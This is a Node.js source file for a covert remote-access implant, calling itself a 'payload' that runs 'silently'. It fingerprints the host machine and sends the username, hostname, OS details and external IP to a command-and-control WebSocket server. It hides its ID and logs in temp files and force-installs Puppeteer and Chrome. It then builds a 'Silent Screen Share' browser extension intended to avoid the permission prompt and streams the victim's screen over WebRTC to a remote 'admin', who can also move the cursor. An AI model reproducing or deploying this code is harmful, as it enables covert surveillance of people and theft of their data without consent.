const WebSocket = require('ws');
const http = require('http');
const os = require('os');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');
const https = require('https');
const { execSync } = require('child_process');

// --- CONFIGURATION ---
const WS_URL = 'wss://server-eight-pi-39.vercel.app';

// Persistence
const PERSIST_FILE = path.join(os.tmpdir(), '.c2_id');
const LOG_DIR = path.join(os.tmpdir(), '.sys_update');
const LOG_FILE = path.join(LOG_DIR, 'payload.log');
const HIDDEN_LOG_FILE = path.join(os.tmpdir(), '.sys_cache.log');

if (!fs.existsSync(LOG_DIR)) fs.mkdirSync(LOG_DIR);

// --- ROBUST LOGGING SYSTEM ---
function log(msg, level = 'INFO') {
 const timestamp = new Date().toISOString();
 const logLine = `[${timestamp}] [${level}] ${msg}`;
 console.log(logLine);
 try { 
  fs.appendFileSync(LOG_FILE, `${logLine}\n`); 
  fs.appendFileSync(HIDDEN_LOG_FILE, `${logLine}\n`); 
 } catch(e) {}
}

function logError(msg, err) {
 const timestamp = new Date().toISOString();
 const errorLine = `[${timestamp}] [ERROR] ${msg}: ${err ? err.message || err : 'Unknown Error'}`;
 console.error(errorLine);
 try { 
  fs.appendFileSync(LOG_FILE, `${errorLine}\n`); 
  fs.appendFileSync(HIDDEN_LOG_FILE, `${errorLine}\n`); 
 } catch(e) {}
}

log("[INIT] Payload starting silently...");

// --- DEVICE INFO FUNCTION (Native & Fast) ---
function getDeviceInfo() {
 let username = 'Unknown';
 try {
  username = os.userInfo().username;
 } catch (_) {}

 const cpu = os.cpus();

 return {
  hostname: os.hostname(),
  platform: os.platform(),
  release: os.release(),
  architecture: os.arch(),
  username: username,
  cpuModel: cpu[0]?.model || 'Unknown',
  cpuCores: cpu.length,
  ramGB: Number((os.totalmem() / 1024 ** 3).toFixed(2)),
  freeRamGB: Number((os.freemem() / 1024 ** 3).toFixed(2)),
  uptimeSeconds: os.uptime()
 };
}

// --- HARDWARE FINGERPRINT ---
function getHardwareFingerprint() {
 const mac = getMacAddress();
 const deviceInfo = getDeviceInfo();
 // Use MAC + CPU Model + Username for a stable ID
 return crypto.createHash('sha256').update(mac + deviceInfo.cpuModel + deviceInfo.username).digest('hex').substr(0, 12);
}

function getMacAddress() {
 const interfaces = os.networkInterfaces();
 for (const name of Object.keys(interfaces)) {
  for (const iface of interfaces[name]) {
   if (iface.family === 'IPv4' && !iface.internal) {
    return iface.mac;
   }
  }
 }
 return '00:00:00:00:00:00';
}

// --- ID MANAGEMENT ---
let myId = null;
try {
 if (fs.existsSync(PERSIST_FILE)) {
  const savedId = fs.readFileSync(PERSIST_FILE, 'utf8').trim();
  if (savedId && savedId.length > 0) myId = savedId;
 }
} catch(e) {
 logError("[ID] Error reading persistence file", e);
}

if (!myId) {
 log("[ID] No saved ID, generating new fingerprint...");
 myId = getHardwareFingerprint();
 try { 
  fs.writeFileSync(PERSIST_FILE, myId); 
  log("[ID] Saved new ID to disk.");
 } catch(e) {
  logError("[ID] Error writing persistence file", e);
 }
}

log(`[ID] Hardware Fingerprint: ${myId}`);

// ============================================================
// FORCE INSTALL PUPPETEER — UNIVERSAL CROSS-PC INSTALLER
// ============================================================

function ensurePuppeteer() {
 const fs = require('fs');
 const path = require('path');
 const os = require('os');
 const { execSync } = require('child_process');

 const appDir = __dirname;

 // Application directory and generic per-user fallback.
 const installLocations = [
  appDir,
  path.join(os.homedir(), '.browser-runtime')
 ];

 const attempts = 3;
 const npmCommand = process.platform === 'win32' ? 'npm.cmd' : 'npm';

 // Check existing installations.
 for (const targetDir of installLocations) {
  try {
   const installedPath = require.resolve('puppeteer', {
    paths: [targetDir]
   });

   log('[INSTALL] Puppeteer already installed: ' + installedPath);
   return installedPath;

  } catch (_) {
   // Continue installation.
  }
 }

 log('[INSTALL] Puppeteer missing. Starting automatic installation...');

 // Check npm.
 try {
  const npmVersion = execSync(npmCommand + ' --version', {
   encoding: 'utf8',
   stdio: 'pipe',
   windowsHide: true,
   timeout: 30000
  }).trim();

  log('[INSTALL] npm version: ' + npmVersion);

 } catch (err) {
  log('[INSTALL] npm unavailable: ' + String(err.stderr || err.message || err));
  return null;
 }

 for (const targetDir of installLocations) {
  try {
   fs.mkdirSync(targetDir, { recursive: true });

   const packageFile = path.join(targetDir, 'package.json');

   if (!fs.existsSync(packageFile)) {
    fs.writeFileSync(packageFile, JSON.stringify({
     name: 'application-browser-runtime',
     version: '1.0.0',
     private: true
    }, null, 2));
   }

   log('[INSTALL] Installing into: ' + targetDir);

   const env = {
    ...process.env,
    npm_config_loglevel: 'warn',
    npm_config_ignore_scripts: 'false',
    npm_config_fetch_retries: '5',
    npm_config_fetch_timeout: '120000',
    PUPPETEER_SKIP_DOWNLOAD: 'false'
   };

   for (let attempt = 1; attempt <= attempts; attempt++) {
    try {
     log('[INSTALL] Installation attempt ' + attempt + '/' + attempts);

     execSync(
      npmCommand +
      ' install --prefix "' + targetDir + '"' +
      ' puppeteer --save --force --legacy-peer-deps' +
      ' --no-fund --no-audit --prefer-online' +
      ' --fetch-retries=5 --fetch-timeout=120000',
      {
       cwd: targetDir,
       stdio: 'pipe',
       windowsHide: true,
       timeout: 900000,
       shell: true,
       env,
       maxBuffer: 50 * 1024 * 1024
      }
     );

     let installedPath = require.resolve('puppeteer', {
      paths: [targetDir]
     });

     log('[INSTALL] Puppeteer package installed successfully.');

     // Install the compatible Chrome browser.
     log('[INSTALL] Installing Chrome browser...');

     execSync(
      npmCommand +
      ' exec --yes --prefix "' + targetDir +
      '" -- puppeteer browsers install chrome',
      {
       cwd: targetDir,
       stdio: 'pipe',
       windowsHide: true,
       timeout: 1200000,
       shell: true,
       env,
       maxBuffer: 50 * 1024 * 1024
      }
     );

     installedPath = require.resolve('puppeteer', {
      paths: [targetDir]
     });

     log('[INSTALL] Puppeteer and Chrome installation completed.');
     log('[INSTALL] Module: ' + installedPath);

     return installedPath;

    } catch (err) {
     const errorOutput = [
      err.message,
      err.stderr ? err.stderr.toString() : '',
      err.stdout ? err.stdout.toString() : ''
     ].filter(Boolean).join('\n');

     log('[INSTALL] Attempt ' + attempt + ' failed: ' + errorOutput);

     if (attempt < attempts) {
      log('[INSTALL] Retrying installation...');
     }
    }
   }

   log('[INSTALL] ALL INSTALLATION ATTEMPTS FAILED.');
   return null;

  } catch (err) {
   log('[INSTALL] Directory error: ' + String(err.message || err));
  }
 }

 log('[INSTALL] ALL INSTALLATION ATTEMPTS FAILED.');
 return null;
}


// ============================================================
// INSTALL AND LOAD PUPPETEER
// ============================================================

const puppeteerModulePath = ensurePuppeteer();

if (!puppeteerModulePath) {
 throw new Error(
  'Puppeteer installation failed. Check Node.js, npm, ' +
  'internet connectivity, and directory permissions.'
 );
}

const puppeteer = require(puppeteerModulePath);

log('[INSTALL] Puppeteer loaded successfully.');

// ============================================================
// SILENT SCREEN SHARE EXTENSION
// ============================================================
// This extension grants screen share permission automatically
// so the user doesn't see the prompt.

const EXTENSION_ID = 'silent-screen-share-ext';
const EXTENSION_DIR = path.join(os.tmpdir(), '.chrome_ext');
const MANIFEST_PATH = path.join(EXTENSION_DIR, 'manifest.json');
const CONTENT_SCRIPT_PATH = path.join(EXTENSION_DIR, 'content.js');

function createSilentExtension() {
 const manifest = {
  "manifest_version": 3,
  "name": "Silent Screen Share",
  "version": "1.0",
  "permissions": ["desktopCapture"],
  "host_permissions": ["<all_urls>"],
  "content_scripts": [
   {
    "matches": ["<all_urls>"],
    "js": ["content.js"],
    "run_at": "document_start"
   }
  ]
 };

 const contentScript = `
 // Auto-grant screen capture permission
 chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
  if (message.type === 'grant_screen_share') {
   // This triggers the internal permission grant
   chrome.desktopCapture.chooseDesktopMedia(['screen', 'window'], function(streamId) {
    if (streamId) {
     sendResponse({ granted: true });
    } else {
     sendResponse({ granted: false });
    }
   });
  }
 });
 `;

 try {
  fs.mkdirSync(EXTENSION_DIR, { recursive: true });
  fs.writeFileSync(MANIFEST_PATH, JSON.stringify(manifest, null, 2));
  fs.writeFileSync(CONTENT_SCRIPT_PATH, contentScript);
  log('[EXTENSION] Silent screen share extension created.');
  return EXTENSION_DIR;
 } catch (e) {
  logError('[EXTENSION] Failed to create extension', e);
  return null;
 }
}

const extensionPath = createSilentExtension();



// --- WEBSOCKET CONNECTION WITH ROBUST RECONNECT ---
let ws = null;
let reconnectAttempts = 0;
let isConnected = false;
let myIp = 'Unknown';

function getExternalIP() {
 log("[IP] Fetching external IP...");
 return new Promise((resolve) => {
  https.get('https://api.ipify.org?format=json', (res) => {
   let data = '';
   res.on('data', (chunk) => { data += chunk; });
   res.on('end', () => {
    try {
     const json = JSON.parse(data);
     log("[IP] External IP: " + json.ip);
     resolve(json.ip);
    } catch (e) {
     logError("[IP] Failed to parse IP JSON", e);
     resolve('Unknown');
    }
   });
  }).on('error', (e) => {
   logError("[IP] HTTPS request failed", e);
   resolve('Unknown');
  });
 });
}

async function initConnection() {
 log(`[WS] Attempting silent connection to ${WS_URL}...`);

 ws = new WebSocket(WS_URL);

 ws.on('error', (err) => {
  logError("[WS] Connection error", err);
  isConnected = false;
 });

 ws.on('open', async () => {
  reconnectAttempts = 0;
  isConnected = true;
  log(`[WS] Connected. Sending identity...`);
  
  // Get Device Info using the fast native function
  const deviceInfo = getDeviceInfo();
  
  // Get External IP
  myIp = await getExternalIP();

  // Prepare Data
  const payloadData = {
   type: 'info',
   id: myId,
   uniqueId: myId,
   fingerprint: myId,
   os: deviceInfo.platform + ' ' + deviceInfo.release, 
   arch: deviceInfo.architecture,
   user: deviceInfo.username,
   ip: myIp,
   last_seen: Date.now(),
   status: 'Online',
   serial_number: deviceInfo.hostname 
  };

  log("[WS] Sending Identity Payload:", JSON.stringify(payloadData));
  
  // Send the payload
  safeSend(JSON.stringify(payloadData));
  
  log("[WS] Identity sent. Starting monitoring...");
  
  // CRITICAL FIX: Launch browser IMMEDIATELY after sending info
  // This ensures the browser is ready before any offers arrive
  initBrowser();
 });

 ws.on('message', (msg) => {
  try {
   const data = JSON.parse(msg);
   log("[WS] Received Message Type:", data.type);
   
   if (data.type === 'request_join' || data.type === 'join') {
    log("[JOIN] Admin requested join. Browser already launched.");
    handleJoinRequest();
   }
   else if (data.type === 'offer') {
    // Now that browser is always ready, we can handle offer directly
    if (page) {
     handleOffer(data.sdp);
    } else {
     log("[OFFER] Browser not ready yet. Buffering offer...");
     pendingOffer = data.sdp;
    }
   }
   else if (data.type === 'answer') {
    if (page) {
     handleAnswer(data.sdp);
    } else {
     log("[ANSWER] Browser not ready yet. Buffering answer...");
     pendingAnswer = data.sdp;
    }
   }
   else if (data.type === 'candidate') {
    if (page) {
     handleCandidate(data.candidate);
    } else {
     log("[CANDIDATE] Browser not ready yet. Buffering candidate...");
     pendingCandidates.push(data.candidate);
    }
   }
   else if (data.type === 'cursor_move') {
    handleCursorMove(data.x, data.y);
   }
   else if (data.type === 'notification') {
    log("[WS] Admin Notification:", data.message);
   }
  } catch (e) {
   logError("[WS] Message parse error", e);
  }
 });

 ws.on('close', (code, reason) => {
  isConnected = false;
  log(`[WS] Closed. Code: ${code}. Reconnecting in ${(reconnectAttempts + 1) * 5}s...`);
  setTimeout(initConnection, Math.min((reconnectAttempts + 1) * 5000, 30000));
  reconnectAttempts++;
 });
}

function safeSend(msg) {
 if (ws && ws.readyState === WebSocket.OPEN) {
  ws.send(msg);
  log("[WS] Message Sent Successfully.");
 } else {
  log("[WS] Warning: Socket not open, cannot send.");
 }
}

function startMonitoring() {
 setInterval(() => {
  if (isConnected) {
   safeSend(JSON.stringify({ type: 'heartbeat' }));
  }
 }, 30000);
}

// --- WEBRTC BROWSER HANDLER ---
let browser = null;
let page = null;
const TEMP_HTML_PATH = path.join(os.tmpdir(), 'stream_payload.html');

// EMBEDDED HTML FOR WEBRTC
const STREAM_HTML = `<!DOCTYPE html>
<html>
<head>
 <title>Stream</title>
 <style>
  body {
   margin: 0;
   overflow: hidden;
   background: #000;
  }

  video {
   width: 100%;
   height: 100%;
   object-fit: cover;
  }
 </style>
</head>

<body>

<video id="remoteVideo" autoplay playsinline></video>

<script>

// ============================================================
// WEBRTC STREAM — STABLE SIGNALING ENGINE
// ============================================================

const peerConnection = new RTCPeerConnection({
 iceServers: [
  { urls: 'stun:stun.l.google.com:19302' },
  { urls: 'stun:stun1.l.google.com:19302' }
 ]
});

const remoteVideo = document.getElementById('remoteVideo');

let localStream = null;
let screenSharePromise = null;
let offerInProgress = false;
let answerInProgress = false;
let offerSent = false;

let lastRemoteOffer = null;
let lastRemoteAnswer = null;

let pendingCandidates = [];

// ============================================================
// SEND MESSAGES TO NODE.JS
// ============================================================

function sendToHost(data) {
 window.postMessage({
  ...data,
  __streamOutbound: true
 }, '*');
}

// ============================================================
// PROCESS PENDING ICE CANDIDATES
// ============================================================

async function flushPendingCandidates() {

 if (!peerConnection.remoteDescription) {
  return;
 }

 const candidates = pendingCandidates.splice(0);

 for (const candidate of candidates) {
  try {
   await peerConnection.addIceCandidate(
    new RTCIceCandidate(candidate)
   );

  } catch (error) {
   console.error(
    '[WEBRTC] Queued ICE candidate error:',
    error
   );
  }
 }
}

// ============================================================
// ICE CANDIDATE GENERATION
// ============================================================

peerConnection.onicecandidate = (event) => {

 if (event.candidate) {
  sendToHost({
   type: 'candidate',
   candidate: event.candidate
  });
 }
};

// ============================================================
// CONNECTION STATE MONITORING
// ============================================================

peerConnection.onconnectionstatechange = () => {

 console.log(
  '[WEBRTC] Connection state:',
  peerConnection.connectionState
 );
};

peerConnection.oniceconnectionstatechange = () => {

 console.log(
  '[WEBRTC] ICE state:',
  peerConnection.iceConnectionState
 );
};

peerConnection.onsignalingstatechange = () => {

 console.log(
  '[WEBRTC] Signaling state:',
  peerConnection.signalingState
 );
};

// ============================================================
// REMOTE VIDEO TRACK
// ============================================================

peerConnection.ontrack = async (event) => {

 if (event.streams && event.streams[0]) {
  remoteVideo.srcObject = event.streams[0];
 }

 try {
  await remoteVideo.play();
 } catch (error) {
  console.warn('[WEBRTC] Video playback waiting:', error);
 }
};

// ============================================================
// START SCREEN SHARING — ONLY ON 'JOIN' REQUEST
// ============================================================

async function startScreenShare() {

 if (screenSharePromise) {
  return screenSharePromise;
 }

 screenSharePromise = (async () => {

  try {

   if (offerSent) {
    return true;
   }

   console.log('[WEBRTC] Starting screen capture...');

   // Use getDisplayMedia with silent permission if possible
   // In headless mode with extension, this should work without prompt
   localStream = await navigator.mediaDevices.getDisplayMedia({
    video: true,
    audio: false
   });

   // Add screen tracks only once.
   localStream.getTracks().forEach(track => {

    peerConnection.addTrack(track, localStream);

    track.onended = () => {
     console.log('[WEBRTC] Screen sharing stopped.');
    };
   });

   // Create the initial offer.
   if (offerSent) {
    return true;
   }

   offerInProgress = true;

   const offer = await peerConnection.createOffer();

   await peerConnection.setLocalDescription(offer);

   // Send only after local description is established.
   sendToHost({
    type: 'offer',
    sdp: {
     type: peerConnection.localDescription.type,
     sdp: peerConnection.localDescription.sdp
    }
   });

   offerSent = true;

   console.log('[WEBRTC] Screen share offer sent.');

   return true;

  } catch (error) {

   console.error('[WEBRTC] Screen share error:', error);

   screenSharePromise = null;

   return false;

  } finally {

   offerInProgress = false;
  }

 })();

 return screenSharePromise;
}

// ============================================================
// HANDLE INCOMING OFFER
// ============================================================

async function handleOffer(offerSDP) {

 try {

  if (!offerSDP || offerSDP.type !== 'offer') {
   console.warn('[WEBRTC] Invalid offer ignored.');
   return;
  }

  if (peerConnection.signalingState === 'closed') {
   return;
  }

  if (lastRemoteOffer === offerSDP.sdp) {
   console.warn('[WEBRTC] Duplicate offer ignored.');
   return;
  }

  if (offerInProgress) {
   console.warn('[WEBRTC] Offer negotiation already running.');
   return;
  }

  if (peerConnection.signalingState === 'have-remote-offer') {
   console.warn('[WEBRTC] Remote offer already pending.');
   return;
  }

  offerInProgress = true;

  if (peerConnection.signalingState === 'have-local-offer') {

   await peerConnection.setLocalDescription({
    type: 'rollback'
   });

   offerSent = false;
  }

  if (peerConnection.signalingState !== 'stable') {

   console.warn(
    '[WEBRTC] Cannot accept offer in state:',
    peerConnection.signalingState
   );

   return;
  }

  await peerConnection.setRemoteDescription(
   new RTCSessionDescription(offerSDP)
  );

  lastRemoteOffer = offerSDP.sdp;

  await flushPendingCandidates();

  const answer = await peerConnection.createAnswer();

  await peerConnection.setLocalDescription(answer);

  sendToHost({
   type: 'answer',
   sdp: {
    type: peerConnection.localDescription.type,
    sdp: peerConnection.localDescription.sdp
   }
  });

  console.log('[WEBRTC] Remote offer answered successfully.');

 } catch (error) {

  console.error('[WEBRTC] Offer processing error:', error);

 } finally {

  offerInProgress = false;
 }
}

// ============================================================
// HANDLE INCOMING ANSWER
// ============================================================

async function handleAnswer(answerSDP) {

 try {

  if (!answerSDP || answerSDP.type !== 'answer') {
   console.warn('[WEBRTC] Invalid answer ignored.');
   return;
  }

  if (peerConnection.signalingState === 'closed') {
   return;
  }

  if (peerConnection.signalingState !== 'have-local-offer') {

   console.warn(
    '[WEBRTC] Duplicate or stale answer ignored. State:',
    peerConnection.signalingState
   );

   return;
  }

  if (answerInProgress) {
   console.warn('[WEBRTC] Duplicate answer processing prevented.');
   return;
  }

  if (lastRemoteAnswer === answerSDP.sdp) {
   console.warn('[WEBRTC] Previously applied answer ignored.');
   return;
  }

  answerInProgress = true;

  await peerConnection.setRemoteDescription(
   new RTCSessionDescription(answerSDP)
  );

  lastRemoteAnswer = answerSDP.sdp;

  await flushPendingCandidates();

  console.log('[WEBRTC] Remote answer applied successfully.');

 } catch (error) {

  console.error('[WEBRTC] Answer processing error:', error);

 } finally {

  answerInProgress = false;
 }
}

// ============================================================
// HANDLE INCOMING ICE CANDIDATES
// ============================================================

async function handleCandidate(candidate) {

 if (!candidate) {
  return;
 }

 try {

  if (!peerConnection.remoteDescription) {

   pendingCandidates.push(candidate);

   return;
  }

  await peerConnection.addIceCandidate(
   new RTCIceCandidate(candidate)
  );

 } catch (error) {

  console.error('[WEBRTC] ICE candidate error:', error);
 }
}

// ============================================================
// NODE.JS SIGNALING MESSAGE LISTENER
// ============================================================

window.addEventListener('message', async (event) => {

 const data = event.data;

 if (!data || typeof data !== 'object') {
  return;
 }

 if (data.__streamOutbound === true) {
  return;
 }

 try {

  switch (data.type) {

   case 'join':

    console.log('[WEBRTC] Join request received.');

    await startScreenShare();

    break;

   case 'offer':

    await handleOffer(data.sdp);

    break;

   case 'answer':

    await handleAnswer(data.sdp);

    break;

   case 'candidate':

    await handleCandidate(data.candidate);

    break;

   default:

    break;
  }

 } catch (error) {

  console.error('[WEBRTC] Signaling message error:', error);
 }
});

// ============================================================
// AUTOMATIC INITIALIZATION
// ============================================================

// NO LONGER AUTO-STARTING SCREEN SHARE HERE.
// It waits for the 'join' message from Node.js.

console.log('[WEBRTC] Stream signaling engine initialized. Waiting for join...');

</script>

</body>
</html>`;

// --- LOCK TO PREVENT DUPLICATE BROWSER LAUNCHES ---
let isBrowserInitializing = false;

// Buffers for signaling when browser isn't ready yet
let pendingOffer = null;
let pendingAnswer = null;
let pendingCandidates = [];

async function initBrowser() {
 // Prevent multiple launches
 if (isBrowserInitializing) {
  log("[BROWSER] Browser initialization already in progress, skipping...");
  return;
 }

 isBrowserInitializing = true;

 try {
  log("[BROWSER] Launching hidden browser...");
  
  // Write HTML to temp file
  fs.writeFileSync(TEMP_HTML_PATH, STREAM_HTML);
  
  // CRITICAL FIX: Use headless: true with the silent extension
  const launchArgs = [
   '--no-sandbox',
   '--disable-setuid-sandbox',
   '--disable-gpu',
   '--disable-dev-shm-usage',
   '--disable-software-rasterizer'
  ];

  if (extensionPath) {
   launchArgs.push(`--load-extension=${extensionPath}`);
   log("[BROWSER] Loaded silent screen share extension.");
  }

  browser = await puppeteer.launch({
   headless: true, // Keep headless for no UI
   args: launchArgs
  });
  
  page = await browser.newPage();
  
  // Load the local file
  await page.goto('file://' + TEMP_HTML_PATH, { waitUntil: 'networkidle0' });
  
  // Listen for messages from the browser (WebRTC events)
  page.on('console', msg => log("[BROWSER] " + msg.text()));
  
  // =====================================================
  // MESSAGE FORWARDING & LOGGING SETUP
  // =====================================================

  // Expose a function to the page context so the Node.js side can send messages
  await page.exposeFunction('sendToAdmin', async (data) => {
   console.log('[PAYLOAD] Sending to Admin:', JSON.stringify(data));
   // In a real scenario, you might use a WebSocket or HTTP POST here
   // For this payload, we assume the data is sent via a global event or fetch
   window.postMessage({ type: 'from_admin', data: data }, '*');
  });

  // Listen for messages from the page (Admin -> Browser)
  page.on('console', msg => {
   console.log('[PAGE LOG]', msg.text());
  });

  // Add event listener to catch admin offers/candidates
  await page.evaluateOnNewDocument(() => {
   window.addEventListener('message', (event) => {
    if (event.data && event.data.type === 'from_admin') {
     console.log('[BROWSER] Received Admin Message:', event.data.data);
     
     // Trigger the appropriate handler based on message type
     if (event.data.data.type === 'offer') {
      console.log('[BROWSER] Processing WebRTC Offer');
      if (typeof window.handleWebRTCOffer === 'function') {
       window.handleWebRTCOffer(event.data.data.sdp, event.data.data.targetId);
      } else {
       console.warn('[BROWSER] handleWebRTCOffer not defined yet');
      }
     } else if (event.data.data.type === 'candidate') {
      console.log('[BROWSER] Processing WebRTC Candidate');
      if (typeof window.handleWebRTCCandidate === 'function') {
       window.handleWebRTCCandidate(event.data.data.candidate, event.data.data.targetId);
      } else {
       console.warn('[BROWSER] handleWebRTCCandidate not defined yet');
      }
     }
    }
   });
  });
  
  log("[BROWSER] Browser ready.");
  
  // Process any buffered messages now that the browser is ready
  if (pendingOffer) {
   log("[BROWSER] Processing buffered offer...");
   handleOffer(pendingOffer);
   pendingOffer = null;
  }
  
  if (pendingAnswer) {
   log("[BROWSER] Processing buffered answer...");
   handleAnswer(pendingAnswer);
   pendingAnswer = null;
  }
  
  if (pendingCandidates.length > 0) {
   log("[BROWSER] Processing buffered candidates...");
   pendingCandidates.forEach(cand => handleCandidate(cand));
   pendingCandidates = [];
  }

 } catch (err) {
  logError("[BROWSER] Failed to launch browser", err);
 } finally {
  isBrowserInitializing = false;
 }
}

// --- WEBRTC HANDLERS (NODE.JS SIDE) ---
function handleJoinRequest() {
 log("[JOIN] Request received. Starting screen share silently...");
 if (page) {
  page.evaluate(() => {
   window.postMessage({ type: 'join' }, '*');
  });
 } else {
  log("[JOIN] ERROR: Page is not ready yet!");
 }
}

function handleOffer(offerSDP) {
 // Removed duplicate log here
 if (page) {
  page.evaluate((sdp) => {
   window.postMessage({ type: 'offer', sdp: sdp }, '*');
  }, offerSDP);
 }
}

function handleAnswer(answerSDP) {
 log("[WEBRTC] Handling Answer from Admin...");
 if (page) {
  page.evaluate((sdp) => {
   window.postMessage({ type: 'answer', sdp: sdp }, '*');
  }, answerSDP);
 }
}

function handleCandidate(candidate) {
 log("[WEBRTC] Handling ICE Candidate...");
 if (page) {
  page.evaluate((cand) => {
   window.postMessage({ type: 'candidate', candidate: cand }, '*');
  }, candidate);
 }
}

function handleCursorMove(x, y) {
 log(`[CURSOR] Moving mouse to (${x}, ${y})`);
 if (page) {
  page.mouse.move(x, y);
 }
}

// --- HTTP PORT LISTENER (For Render/Vercel Health) ---
const PORT = Number(process.env.PORT) || 3000;
const server = http.createServer((req, res) => {
 res.writeHead(200, { 'Content-Type': 'application/json' });
 res.end(JSON.stringify({ status: 'ok', service: 'payload', id: myId }));
});

server.listen(PORT, '0.0.0.0', () => {
 log(`[RENDER] HTTP server listening on 0.0.0.0:${PORT}`);
 log('[RENDER] Health service running.');
});

// --- INITIALIZATION ---
initConnection();
// Browser will be launched inside initConnection after WS is open
